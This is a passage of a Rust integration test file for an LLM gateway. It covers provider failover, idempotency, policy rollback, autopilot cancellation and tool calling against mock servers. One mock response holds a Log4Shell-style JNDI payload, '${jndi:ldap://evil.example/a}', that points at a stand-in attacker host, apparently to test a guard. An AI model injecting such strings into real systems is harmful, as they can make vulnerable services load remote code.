//! End-to-end integration tests for core `lupum` extensions:
//! - Native Anthropic Messages & Google Gemini `ModelProvider` adapters + cross-provider failover
//! - Drop-in OpenAI-compatible `POST /v1/chat/completions` ingress + `Idempotency-Key` dedup
//! - Durable `policy.history.jsonl` persistence across WAL restart, `GET /v1/policy/history`,
//!   `POST /v1/optimizer/rollback`, and offline `replay_wal_directory`
//! - Cooperative autopilot cancellation (`POST /v1/autopilot/runs/{session}/cancel`)

mod common;

use std::sync::Arc;
use std::time::Duration;

use axum::body::Body;
use axum::http::{HeaderMap, Request, StatusCode};
use axum::routing::post;
use axum::{Json, Router};
use common::json_body;
use loup::{
    ChatRequest, Epoch, PolicyVersion, RouteTarget, RoutingPolicy, SessionId, ValidatedName,
};
use lupo::OptimizerConfig;
use maximus::{
    AgentHaltReason, AnthropicConfig, AnthropicProvider, AutopilotRunRequest, CircuitBreakerConfig,
    DeterministicLocalProvider, FilePartitionStorage, GatewayConfig, GeminiConfig, GeminiProvider,
    MemoryPartitionStorage, ModelProvider, NonEmptyResponseVerifier, ProviderError,
    ProviderRegistry, ServicePipeline, ToolDefinition, ToolFuture, ToolHandler, VerifierRegistry,
    build_router, replay_wal_directory,
};
use serde_json::{Value, json};
use tower::ServiceExt;

#[tokio::test]
async fn anthropic_and_gemini_providers_route_failover_and_preserve_usage_accounting() {
    // 1. Mock Anthropic server (returns 503 on first call to exercise cross-provider failover,
    //    then 200 on direct Anthropic call verifying x-api-key + anthropic-version + system split).
    let anthropic_calls = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let anthropic_calls_srv = Arc::clone(&anthropic_calls);
    let anthropic_app = Router::new().route(
        "/v1/messages",
        post(move |headers: HeaderMap, body: axum::Json<Value>| {
            let calls = Arc::clone(&anthropic_calls_srv);
            async move {
                assert_eq!(headers.get("x-api-key").unwrap(), "sk-ant-test");
                assert_eq!(headers.get("anthropic-version").unwrap(), "2023-06-01");
                let n = calls.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                if n == 0 {
                    return (
                        StatusCode::SERVICE_UNAVAILABLE,
                        axum::Json(json!({"error": "overloaded"})),
                    );
                }
                assert_eq!(body["system"], "Be concise.");
                (
                    StatusCode::OK,
                    axum::Json(json!({
                        "id": "msg_01",
                        "type": "message",
                        "role": "assistant",
                        "content": [{"type": "text", "text": "anthropic-certified-reply"}],
                        "usage": {
                            "input_tokens": 22,
                            "output_tokens": 11,
                            "cache_read_input_tokens": 5
                        }
                    })),
                )
            }
        }),
    );
    let ant_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let ant_addr = ant_listener.local_addr().unwrap();
    let ant_srv = tokio::spawn(async move {
        let _ = axum::serve(ant_listener, anthropic_app).await;
    });

    // 2. Mock Gemini server verifying x-goog-api-key + systemInstruction + usageMetadata.
    let gemini_app = Router::new().route(
        "/v1beta/models/gemini-2.5-pro:generateContent",
        post(|headers: HeaderMap, body: axum::Json<Value>| async move {
            assert_eq!(headers.get("x-goog-api-key").unwrap(), "AIza-test-key");
            assert_eq!(body["systemInstruction"]["parts"][0]["text"], "Be concise.");
            (
                StatusCode::OK,
                axum::Json(json!({
                    "candidates": [{
                        "content": {
                            "role": "model",
                            "parts": [{"text": "gemini-failover-reply"}]
                        }
                    }],
                    "usageMetadata": {
                        "promptTokenCount": 19,
                        "candidatesTokenCount": 9,
                        "cachedContentTokenCount": 4
                    }
                })),
            )
        }),
    );
    let gem_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let gem_addr = gem_listener.local_addr().unwrap();
    let gem_srv = tokio::spawn(async move {
        let _ = axum::serve(gem_listener, gemini_app).await;
    });

    let ant_cfg = AnthropicConfig {
        name: ValidatedName::new("anthropic").unwrap(),
        endpoint_uri: format!("http://{ant_addr}/v1/messages").parse().unwrap(),
        api_key: "sk-ant-test".to_owned(),
        anthropic_version: "2023-06-01".to_owned(),
        timeout: Duration::from_secs(5),
        max_response_bytes: 64 * 1024,
    };
    assert!(format!("{ant_cfg:?}").contains("<redacted>"));
    assert!(!format!("{ant_cfg:?}").contains("sk-ant-test"));

    let gem_cfg = GeminiConfig {
        name: ValidatedName::new("gemini").unwrap(),
        base_uri: format!("http://{gem_addr}/v1beta").parse().unwrap(),
        api_key: "AIza-test-key".to_owned(),
        timeout: Duration::from_secs(5),
        max_response_bytes: 64 * 1024,
    };
    assert!(format!("{gem_cfg:?}").contains("<redacted>"));
    assert!(!format!("{gem_cfg:?}").contains("AIza-test-key"));

    let mut providers = ProviderRegistry::new();
    providers.register(Arc::new(AnthropicProvider::try_new(ant_cfg).unwrap()));
    providers.register(Arc::new(GeminiProvider::try_new(gem_cfg).unwrap()));

    let mut verifiers = VerifierRegistry::new();
    verifiers.register(Arc::new(NonEmptyResponseVerifier::new(1)));

    let policy = RoutingPolicy {
        version: PolicyVersion(1),
        targets: vec![
            RouteTarget {
                route_id: ValidatedName::new("claude-primary").unwrap(),
                provider: ValidatedName::new("anthropic").unwrap(),
                model: ValidatedName::new("claude-sonnet-4-5").unwrap(),
                max_context_tokens: 200_000,
                cost_in_micro_usd_per_1k: 3_000,
                cost_out_micro_usd_per_1k: 15_000,
                weight: 100,
                enabled: true,
            },
            RouteTarget {
                route_id: ValidatedName::new("gemini-fallback").unwrap(),
                provider: ValidatedName::new("gemini").unwrap(),
                model: ValidatedName::new("gemini-2.5-pro").unwrap(),
                max_context_tokens: 1_000_000,
                cost_in_micro_usd_per_1k: 1_250,
                cost_out_micro_usd_per_1k: 5_000,
                weight: 1,
                enabled: true,
            },
        ],
    };

    let cfg = GatewayConfig::default();
    let storage = MemoryPartitionStorage::new(Epoch(0), cfg.partition.max_record_bytes);
    let pipeline =
        ServicePipeline::open_memory(cfg, storage, policy, providers, verifiers).unwrap();
    let app = build_router(pipeline);

    // Call 1 via drop-in OpenAI `/v1/chat/completions` with model="auto":
    // selects high-weight `claude-primary` first, receives 503, and fails over to `gemini-fallback`!
    let resp1 = app
        .clone()
        .oneshot(
            Request::post("/v1/chat/completions")
                .header("content-type", "application/json")
                .header("idempotency-key", "cross-provider-1")
                .body(Body::from(
                    json!({
                        "model": "auto",
                        "seed": 0,
                        "messages": [
                            {"role": "system", "content": "Be concise."},
                            {"role": "user", "content": "Hello multi-provider"}
                        ],
                        "max_tokens": 128
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp1.status(), StatusCode::OK);
    let j1 = json_body(resp1).await;
    assert_eq!(j1["object"], "chat.completion");
    assert_eq!(
        j1["choices"][0]["message"]["content"],
        "gemini-failover-reply"
    );
    assert_eq!(j1["lupum"]["provider"], "gemini");
    assert_eq!(j1["usage"]["prompt_tokens"], 19);
    assert_eq!(j1["usage"]["completion_tokens"], 9);
    assert_eq!(j1["lupum"]["deduplicated"], false);

    // Repeating same Idempotency-Key deduplicates idempotently!
    let resp1_dup = app
        .clone()
        .oneshot(
            Request::post("/v1/chat/completions")
                .header("content-type", "application/json")
                .header("idempotency-key", "cross-provider-1")
                .body(Body::from(
                    json!({
                        "model": "auto",
                        "seed": 0,
                        "messages": [
                            {"role": "system", "content": "Be concise."},
                            {"role": "user", "content": "Hello multi-provider"}
                        ],
                        "max_tokens": 128
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp1_dup.status(), StatusCode::OK);
    let j1_dup = json_body(resp1_dup).await;
    assert_eq!(j1_dup["lupum"]["deduplicated"], true);
    assert_eq!(j1_dup["lupum"]["episode_id"], j1["lupum"]["episode_id"]);

    // Call 2: Anthropic succeeds directly!
    let resp2 = app
        .clone()
        .oneshot(
            Request::post("/v1/chat/completions")
                .header("content-type", "application/json")
                .header("idempotency-key", "cross-provider-2")
                .body(Body::from(
                    json!({
                        "model": "claude-primary",
                        "messages": [
                            {"role": "system", "content": "Be concise."},
                            {"role": "user", "content": "Second turn"}
                        ]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp2.status(), StatusCode::OK);
    let j2 = json_body(resp2).await;
    assert_eq!(
        j2["choices"][0]["message"]["content"],
        "anthropic-certified-reply"
    );
    assert_eq!(j2["lupum"]["provider"], "anthropic");
    // Anthropic total prompt tokens include input_tokens (22) + cache_read_input_tokens (5).
    assert_eq!(j2["usage"]["prompt_tokens"], 27);
    assert_eq!(j2["usage"]["completion_tokens"], 11);

    // stream=true emits OpenAI-compliant SSE chunks with lupum verification headers.
    let stream_resp = app
        .oneshot(
            Request::post("/v1/chat/completions")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "model": "auto",
                        "messages": [
                            {"role": "system", "content": "Be concise."},
                            {"role": "user", "content": "hi"}
                        ],
                        "stream": true
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(stream_resp.status(), StatusCode::OK);
    assert!(
        stream_resp
            .headers()
            .get("content-type")
            .and_then(|v| v.to_str().ok())
            .is_some_and(|ct| ct.contains("text/event-stream"))
    );
    assert_eq!(
        stream_resp
            .headers()
            .get("x-lupum-streaming")
            .and_then(|v| v.to_str().ok()),
        Some("true")
    );
    let sse_bytes = axum::body::to_bytes(stream_resp.into_body(), 1024 * 1024)
        .await
        .unwrap();
    let sse_text = String::from_utf8(sse_bytes.to_vec()).unwrap();
    assert!(sse_text.contains("chat.completion.chunk"));
    assert!(sse_text.contains("\"verified_pass\":true"));
    assert!(
        sse_text.contains("anthropic-certified-reply")
            || sse_text.contains("gemini-failover-reply")
    );
    assert!(sse_text.contains("data: [DONE]"));

    ant_srv.abort();
    gem_srv.abort();
}

#[tokio::test]
async fn durable_policy_survives_wal_restart_supports_rollback_and_offline_replay() {
    let dir = std::env::temp_dir().join(format!("lupum-policy-replay-test-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);

    let make_components = || {
        let mut providers = ProviderRegistry::new();
        providers.register(Arc::new(DeterministicLocalProvider::new(
            ValidatedName::new("local").unwrap(),
            "lupum-local",
        )));
        let mut verifiers = VerifierRegistry::new();
        verifiers.register(Arc::new(NonEmptyResponseVerifier::new(1)));
        let policy = RoutingPolicy {
            version: PolicyVersion(1),
            targets: vec![
                RouteTarget {
                    route_id: ValidatedName::new("local-fast").unwrap(),
                    provider: ValidatedName::new("local").unwrap(),
                    model: ValidatedName::new("fast-v1").unwrap(),
                    max_context_tokens: 32_768,
                    cost_in_micro_usd_per_1k: 10,
                    cost_out_micro_usd_per_1k: 20,
                    weight: 20,
                    enabled: true,
                },
                RouteTarget {
                    route_id: ValidatedName::new("local-deep").unwrap(),
                    provider: ValidatedName::new("local").unwrap(),
                    model: ValidatedName::new("deep-v1").unwrap(),
                    max_context_tokens: 131_072,
                    cost_in_micro_usd_per_1k: 500,
                    cost_out_micro_usd_per_1k: 1000,
                    weight: 20,
                    enabled: true,
                },
            ],
        };
        let cfg = GatewayConfig {
            optimizer: OptimizerConfig {
                min_total_samples: 4,
                min_samples_per_arm: 2,
                min_overall_pass_rate_bps: 5_000,
                ..OptimizerConfig::default()
            },
            ..GatewayConfig::default()
        };
        (cfg, policy, providers, verifiers)
    };

    // Boot #1: record 4 episodes across both routes, promote v1 -> v2.
    {
        let (cfg, policy, providers, verifiers) = make_components();
        let wal = FilePartitionStorage::open(&dir, cfg.partition.max_record_bytes).unwrap();
        let pipeline =
            ServicePipeline::open_file_wal(cfg, wal, policy, providers, verifiers).unwrap();
        let app = build_router(pipeline);

        for i in 0..4u64 {
            let route = if i < 2 { "local-fast" } else { "local-deep" };
            let resp = app
                .clone()
                .oneshot(
                    Request::post("/v1/messages")
                        .header("content-type", "application/json")
                        .body(Body::from(
                            json!({
                                "session_id": 77,
                                "request_id": i,
                                "route_hint": route,
                                "task_group": "wal-replay-grp",
                                "messages": [{"role": "user", "content": format!("msg {i}")}]
                            })
                            .to_string(),
                        ))
                        .unwrap(),
                )
                .await
                .unwrap();
            assert_eq!(resp.status(), StatusCode::OK);
        }

        let eval = app
            .clone()
            .oneshot(
                Request::post("/v1/optimizer/evaluate")
                    .header("content-type", "application/json")
                    .body(Body::from(json!({"apply": true}).to_string()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(eval.status(), StatusCode::OK);
        let eval_j = json_body(eval).await;
        assert_eq!(eval_j["applied"], true);
        assert_eq!(eval_j["active_policy_version"], 2);
    }

    // Boot #2: reopen WAL from disk -> active policy MUST restore v2 automatically!
    let promoted_epoch = {
        let (cfg, policy, providers, verifiers) = make_components();
        let wal = FilePartitionStorage::open(&dir, cfg.partition.max_record_bytes).unwrap();
        let pipeline =
            ServicePipeline::open_file_wal(cfg, wal, policy, providers, verifiers).unwrap();
        let app = build_router(pipeline);

        let hist_resp = app
            .clone()
            .oneshot(
                Request::get("/v1/policy/history")
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(hist_resp.status(), StatusCode::OK);
        let hist = json_body(hist_resp).await;
        assert_eq!(hist["active_version"], 2);
        assert_eq!(hist["entries"].as_array().unwrap().len(), 2);

        // Rollback to v1 -> monotonically creates v3 with v1's exact weights (20, 20).
        let rb_resp = app
            .clone()
            .oneshot(
                Request::post("/v1/optimizer/rollback")
                    .header("content-type", "application/json")
                    .body(Body::from(json!({"target_version": 1}).to_string()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(rb_resp.status(), StatusCode::OK);
        assert_eq!(
            rb_resp.headers().get("etag").and_then(|v| v.to_str().ok()),
            Some("\"policy-v3\"")
        );
        let rb = json_body(rb_resp).await;
        assert_eq!(rb["policy_version"], 3);
        assert_eq!(rb["reason"], "rollback_to_v1");
        assert_eq!(rb["targets"][0]["weight"], 20);
        assert_eq!(rb["targets"][1]["weight"], 20);

        let health = json_body(
            app.oneshot(Request::get("/healthz").body(Body::empty()).unwrap())
                .await
                .unwrap(),
        )
        .await;
        health["epoch"].as_u64().unwrap()
    };

    // Offline read-only WAL replay: MUST NOT mutate durable_epoch, verifies all frames,
    // policy history chain (3 entries, latest v3), and ExactSum64 group summaries.
    let r1 = replay_wal_directory(&dir, OptimizerConfig::default()).unwrap();
    let r2 = replay_wal_directory(&dir, OptimizerConfig::default()).unwrap();
    assert_eq!(r1, r2);
    assert_eq!(r1.durable_epoch, promoted_epoch);
    assert_eq!(r1.frames_verified, 4);
    assert_eq!(r1.episodes_rehydrated, 4);
    assert_eq!(r1.verified_passes, 4);
    assert!(r1.policy_history_valid);
    assert_eq!(r1.policy_history_entries, 3);
    assert_eq!(r1.latest_policy_version, Some(3));
    assert_eq!(r1.groups.len(), 1);
    assert_eq!(r1.groups[0].task_group, "wal-replay-grp");
    assert_eq!(r1.groups[0].rollout_count, 4);
    assert_eq!(r1.replay_digest_sha256.len(), 64);

    let _ = std::fs::remove_dir_all(&dir);
}

struct SlowFailProvider;

impl ModelProvider for SlowFailProvider {
    fn name(&self) -> &str {
        "slow-fail"
    }

    fn complete<'a>(
        &'a self,
        target: &'a RouteTarget,
        _request: &'a ChatRequest,
    ) -> maximus::provider::ProviderFuture<'a, loup::ChatResponse> {
        Box::pin(async move {
            tokio::time::sleep(Duration::from_millis(80)).await;
            Ok(loup::ChatResponse {
                provider: target.provider.clone(),
                model: target.model.clone(),
                content: "still-not-passing".to_owned(),
                usage: loup::TokenUsage {
                    prompt_tokens: 8,
                    completion_tokens: 4,
                    cached_tokens: 0,
                },
                latency_us: 80_000,
            })
        })
    }

    fn complete_with_options<'a>(
        &'a self,
        target: &'a RouteTarget,
        request: &'a ChatRequest,
        _options: &'a maximus::provider::CompletionOptions,
    ) -> maximus::provider::ProviderFuture<'a, maximus::provider::ProviderCompletion> {
        Box::pin(async move {
            let response = self.complete(target, request).await?;
            Ok(maximus::provider::ProviderCompletion {
                response,
                tool_calls: Vec::new(),
                finish_reason: "stop".to_owned(),
                usage_measured: true,
            })
        })
    }
}

#[tokio::test]
async fn autopilot_cooperative_cancel_endpoint_halts_active_session_cleanly() {
    let cfg = GatewayConfig::default();
    let storage = MemoryPartitionStorage::new(Epoch(0), cfg.partition.max_record_bytes);
    let mut providers = ProviderRegistry::new();
    providers.register(Arc::new(SlowFailProvider));
    let mut verifiers = VerifierRegistry::new();
    verifiers.register(Arc::new(maximus::ContainsTokenVerifier::new(
        ValidatedName::new("must-contain-qed").unwrap(),
        "QED",
    )));
    let policy = RoutingPolicy {
        version: PolicyVersion(1),
        targets: vec![RouteTarget {
            route_id: ValidatedName::new("slow-arm").unwrap(),
            provider: ValidatedName::new("slow-fail").unwrap(),
            model: ValidatedName::new("slow-v1").unwrap(),
            max_context_tokens: 8_192,
            cost_in_micro_usd_per_1k: 10,
            cost_out_micro_usd_per_1k: 10,
            weight: 10,
            enabled: true,
        }],
    };
    let pipeline =
        ServicePipeline::open_memory(cfg, storage, policy, providers, verifiers).unwrap();
    let app = build_router(pipeline.clone());

    let session = SessionId(909);
    let run_pipeline = pipeline.clone();
    let run_task = tokio::spawn(async move {
        run_pipeline
            .run_autopilot(AutopilotRunRequest {
                session,
                first_request_id: Some(loup::RequestId(0)),
                goal: "produce QED".to_owned(),
                route_hint: None,
                task_group: None,
                selected_verifiers: Vec::new(),
                config: loopem::AutopilotConfig {
                    max_turns: 8,
                    max_consecutive_failures: 8,
                    ..loopem::AutopilotConfig::default()
                },
                spoor_floor: None,
            })
            .await
    });

    // Wait briefly for turn 1 to begin, then cancel via HTTP endpoint.
    tokio::time::sleep(Duration::from_millis(30)).await;
    let cancel_resp = app
        .oneshot(
            Request::post("/v1/autopilot/runs/909/cancel")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(cancel_resp.status(), StatusCode::OK);
    let cancel_json = json_body(cancel_resp).await;
    assert_eq!(cancel_json["cancelled"], true);

    let report = run_task.await.unwrap().unwrap();
    assert_eq!(
        report.state,
        loopem::AutopilotState::Halted(loopem::HaltReason::Cancelled)
    );
    assert!(report.turns_executed < 8);
}

#[tokio::test]
async fn fluent_rust_builders_inline_verifiers_and_rollouts_work_end_to_end() {
    // 1. Starter config template round-trips through JSON and validates optimizer/work budget specs.
    let template = maximus::GatewayFileConfig::example_template();
    let serialized = serde_json::to_vec(&template).unwrap();
    let parsed = maximus::GatewayFileConfig::from_json_slice(&serialized).unwrap();
    assert_eq!(parsed.routes.len(), 2);
    assert_eq!(parsed.optimizer.min_total_samples, 4);
    assert_eq!(parsed.per_request_work_budget.read_words, 65_536);

    // 2. Fluent Rust builder constructs a multi-route pipeline cleanly without boilerplate.
    let pipeline = ServicePipeline::builder()
        .local_provider("local", "alpha")
        .route("fast-arm", "local", "fast-v1")
        .weight(60)
        .cost_per_1k(10, 20)
        .add()
        .route("deep-arm", "local", "deep-v1")
        .weight(40)
        .cost_per_1k(100, 200)
        .add()
        .build()
        .unwrap();

    // 3. Fluent TurnBuilder with auto-allocated session/request IDs and inline verifiers.
    let out = pipeline
        .turn("hello deterministic world")
        .system("be concise")
        .task_group("builder-smoke")
        .verify_contains("alpha:fast-v1")
        .verify_not_contains("FORBIDDEN_SECRET")
        .verify_max_chars(256)
        .route("fast-v1") // resolves by model name too!
        .send()
        .await
        .unwrap();
    assert!(!out.deduplicated);
    assert_eq!(out.episode.route_id.as_str(), "fast-arm");
    assert!(out.episode.all_verifiers_passed());
    assert_eq!(out.episode.verifiers.len(), 3);

    // 4. Fluent RolloutBuilder executes 4 concurrent verified rollouts & ranks best episode.
    let cohort = pipeline
        .rollouts("solve 2 + 2")
        .samples(4)
        .routes(["fast-arm", "deep-arm"])
        .task_group("cohort-math")
        .verify_contains("solve 2 + 2")
        .concurrency(2)
        .run()
        .await
        .unwrap();
    assert_eq!(cohort.episodes.len(), 4);
    assert_eq!(cohort.task_group, "cohort-math");
    assert!(cohort.best_episode.all_verifiers_passed());
    assert_eq!(cohort.best_episode.route_id.as_str(), "fast-arm"); // cheaper tie-break wins
    let group = cohort.group_advantages.expect("ExactSum64 group report");
    assert_eq!(group.advantages.len(), 4);

    // 5. Fluent AutopilotBuilder with auto-allocated session & request IDs.
    let auto = pipeline
        .autopilot("verify fluent autopilot")
        .max_turns(3)
        .max_total_tokens(16_000)
        .run()
        .await
        .unwrap();
    assert!(matches!(
        auto.state,
        loopem::AutopilotState::Completed { .. }
    ));
    assert_eq!(auto.turns_executed, 1);
}

#[tokio::test]
async fn redesigned_http_api_supports_prompt_shorthand_rollouts_live_routes_and_episode_filters() {
    let pipeline = ServicePipeline::builder()
        .local_provider("local", "lupum-sim")
        .route("arm-a", "local", "model-a")
        .weight(50)
        .cost_per_1k(10, 20)
        .add()
        .route("arm-b", "local", "model-b")
        .weight(50)
        .cost_per_1k(100, 200)
        .add()
        .build()
        .unwrap();
    let app = build_router(pipeline);

    // 1. Zero-boilerplate POST /v1/messages with prompt shorthand, auto IDs, and inline verifiers.
    let msg_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/messages")
                .header("content-type", "application/json")
                .header("idempotency-key", "msg-key-1")
                .body(Body::from(
                    json!({
                        "session": "alice-workspace",
                        "prompt": "quick status check",
                        "task_group": "ops",
                        "route_hint": "model-a",
                        "inline_verifiers": [
                            {"kind": "contains", "substring": "quick status check"},
                            {"kind": "max_chars", "max_chars": 500}
                        ]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(msg_resp.status(), StatusCode::OK);
    assert_eq!(
        msg_resp
            .headers()
            .get("x-lupum-route-id")
            .and_then(|v| v.to_str().ok()),
        Some("arm-a")
    );
    assert_eq!(
        msg_resp
            .headers()
            .get("x-lupum-verified")
            .and_then(|v| v.to_str().ok()),
        Some("true")
    );
    let msg_json = json_body(msg_resp).await;
    let first_ep_id = msg_json["episode"]["episode_id"].as_u64().unwrap();
    assert_eq!(
        msg_json["episode"]["verifiers"].as_array().unwrap().len(),
        2
    );

    // 2. GET /v1/episodes/{episode_id} + structured 404 envelope with retryable=false.
    let single_resp = app
        .clone()
        .oneshot(
            Request::get(format!("/v1/episodes/{first_ep_id}"))
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(single_resp.status(), StatusCode::OK);
    let single_json = json_body(single_resp).await;
    assert_eq!(single_json["episode_id"], first_ep_id);

    let missing_resp = app
        .clone()
        .oneshot(
            Request::get("/v1/episodes/999999")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(missing_resp.status(), StatusCode::NOT_FOUND);
    let missing_json = json_body(missing_resp).await;
    assert_eq!(missing_json["error"], "not_found");
    assert_eq!(missing_json["retryable"], false);

    // 3. POST /v1/rollouts executes 4 samples and computes exact GRPO/RLOO group advantages.
    let rollouts_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/rollouts")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "prompt": "evaluate cohort",
                        "samples": 4,
                        "routes": ["arm-a", "arm-b"],
                        "task_group": "http-cohort",
                        "inline_verifiers": [
                            {"kind": "contains", "substring": "arm-a"}
                        ]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(rollouts_resp.status(), StatusCode::OK);
    let rollouts_json = json_body(rollouts_resp).await;
    assert_eq!(rollouts_json["samples_executed"], 4);
    assert_eq!(rollouts_json["group_advantages"]["rollout_count"], 4);

    // 4. Filtered GET /v1/episodes?task_group=ops&verified_pass=true returns exact subset.
    let filtered_resp = app
        .clone()
        .oneshot(
            Request::get("/v1/episodes?task_group=ops&verified_pass=true")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(filtered_resp.status(), StatusCode::OK);
    let filtered_json = json_body(filtered_resp).await;
    assert_eq!(filtered_json["count"], 1);
    assert_eq!(filtered_json["total_matched"], 1);
    assert_eq!(filtered_json["episodes"][0]["episode_id"], first_ep_id);

    // 5. Live Route & Policy Control Plane: GET /v1/policy, GET /v1/routes, POST /v1/routes, PATCH /v1/routes/{id}, GET /v1/verifiers.
    let policy_resp = app
        .clone()
        .oneshot(Request::get("/v1/policy").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(policy_resp.status(), StatusCode::OK);
    let policy_rep_etag = policy_resp
        .headers()
        .get("etag")
        .and_then(|v| v.to_str().ok())
        .expect("GET /v1/policy emits strong representation ETag");
    assert!(
        policy_rep_etag.starts_with("\"policy-rep-v1-") && policy_rep_etag.ends_with('"'),
        "unexpected GET /v1/policy representation ETag: {policy_rep_etag}"
    );
    assert_eq!(
        policy_resp
            .headers()
            .get("x-lupum-policy-etag")
            .and_then(|v| v.to_str().ok()),
        Some("\"policy-v1\"")
    );
    let policy_json = json_body(policy_resp).await;
    assert_eq!(policy_json["policy_version"], 1);
    assert_eq!(policy_json["enabled_routes"], 2);

    let add_route_resp = app
        .clone()
        .oneshot(
            Request::post("/v1/routes")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "route_id": "arm-c",
                        "provider": "local",
                        "model": "model-c",
                        "weight": 25,
                        "reason": "canary-rollout"
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(add_route_resp.status(), StatusCode::CREATED);
    let added_json = json_body(add_route_resp).await;
    assert_eq!(added_json["policy_version"], 2);
    assert_eq!(added_json["reason"], "canary-rollout");

    let patch_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("PATCH")
                .uri("/v1/routes/arm-b")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({"weight": 80, "enabled": true, "reason": "boost-arm-b"}).to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(patch_resp.status(), StatusCode::OK);
    let patched_json = json_body(patch_resp).await;
    assert_eq!(patched_json["policy_version"], 3);

    let routes_resp = app
        .clone()
        .oneshot(Request::get("/v1/routes").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(routes_resp.status(), StatusCode::OK);
    let routes_json = json_body(routes_resp).await;
    assert_eq!(routes_json["count"], 3);
    assert_eq!(routes_json["policy_version"], 3);

    let verifiers_resp = app
        .clone()
        .oneshot(Request::get("/v1/verifiers").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(verifiers_resp.status(), StatusCode::OK);
    let verifiers_json = json_body(verifiers_resp).await;
    assert!(verifiers_json["count"].as_u64().unwrap() >= 1);
    assert!(
        verifiers_json["inline_verifier_kinds"]
            .as_array()
            .unwrap()
            .iter()
            .any(|v| v == "json_field_equals")
    );

    // 6. Structured POST /v1/autopilot/runs with auto-allocated session & request IDs.
    let auto_resp = app
        .oneshot(
            Request::post("/v1/autopilot/runs")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "goal": "zero-boilerplate autopilot",
                        "max_turns": 2,
                        "max_total_tokens": 12000
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(auto_resp.status(), StatusCode::OK);
    let auto_json = json_body(auto_resp).await;
    assert_eq!(auto_json["state"], "completed");
    assert!(auto_json["final_episode_id"].as_u64().is_some());
}

async fn spawn_mock_server(app: Router) -> (std::net::SocketAddr, tokio::task::JoinHandle<()>) {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let handle = tokio::spawn(async move {
        let _ = axum::serve(listener, app).await;
    });
    (addr, handle)
}

#[tokio::test]
async fn multi_provider_tool_calling_structured_output_rlvr_and_wolfgang_guard_work_end_to_end() {
    // 1. Mock Anthropic server returning text + tool_use block, verifying input_schema translation.
    let ant_app = Router::new().route(
        "/v1/messages",
        post(|Json(body): Json<serde_json::Value>| async move {
            assert_eq!(body["tools"][0]["name"], "lookup_weather");
            assert!(body["tools"][0]["input_schema"].is_object());
            assert_eq!(body["tool_choice"]["type"], "tool");
            assert_eq!(body["tool_choice"]["name"], "lookup_weather");
            assert_eq!(body["temperature"], 0.2);
            (
                StatusCode::OK,
                Json(json!({
                    "id": "msg_tool_1",
                    "type": "message",
                    "stop_reason": "tool_use",
                    "content": [
                        {"type": "text", "text": "Checking Boston weather."},
                        {
                            "type": "tool_use",
                            "id": "toolu_01",
                            "name": "lookup_weather",
                            "input": {"city": "Boston", "unit": "celsius"}
                        }
                    ],
                    "usage": {"input_tokens": 25, "output_tokens": 14}
                })),
            )
        }),
    );
    let (ant_addr, ant_srv) = spawn_mock_server(ant_app).await;

    // 2. Mock Gemini server returning functionCall part OR exploit-tainted functionCall.
    let gem_app = Router::new().route(
        "/v1beta/models/gemini-2.5-flash:generateContent",
        post(|Json(body): Json<serde_json::Value>| async move {
            assert_eq!(
                body["tools"][0]["functionDeclarations"][0]["name"],
                "run_query"
            );
            assert_eq!(body["toolConfig"]["functionCallingConfig"]["mode"], "ANY");
            let prompt = body["contents"][0]["parts"][0]["text"]
                .as_str()
                .unwrap_or("");
            if prompt.contains("evil") {
                return (
                    StatusCode::OK,
                    Json(json!({
                        "candidates": [{
                            "content": {
                                "role": "model",
                                "parts": [{
                                    "functionCall": {
                                        "name": "run_query",
                                        "args": {"sql": "${jndi:ldap://evil.example/a}"}
                                    }
                                }]
                            }
                        }],
                        "usageMetadata": {"promptTokenCount": 10, "candidatesTokenCount": 8}
                    })),
                );
            }
            (
                StatusCode::OK,
                Json(json!({
                    "candidates": [{
                        "content": {
                            "role": "model",
                            "parts": [{
                                "functionCall": {
                                    "name": "run_query",
                                    "args": {"sql": "SELECT count(*) FROM episodes"}
                                }
                            }]
                        }
                    }],
                    "usageMetadata": {"promptTokenCount": 12, "candidatesTokenCount": 9}
                })),
            )
        }),
    );
    let (gem_addr, gem_srv) = spawn_mock_server(gem_app).await;

    let ant = AnthropicProvider::try_new(AnthropicConfig {
        name: ValidatedName::new("anthropic").unwrap(),
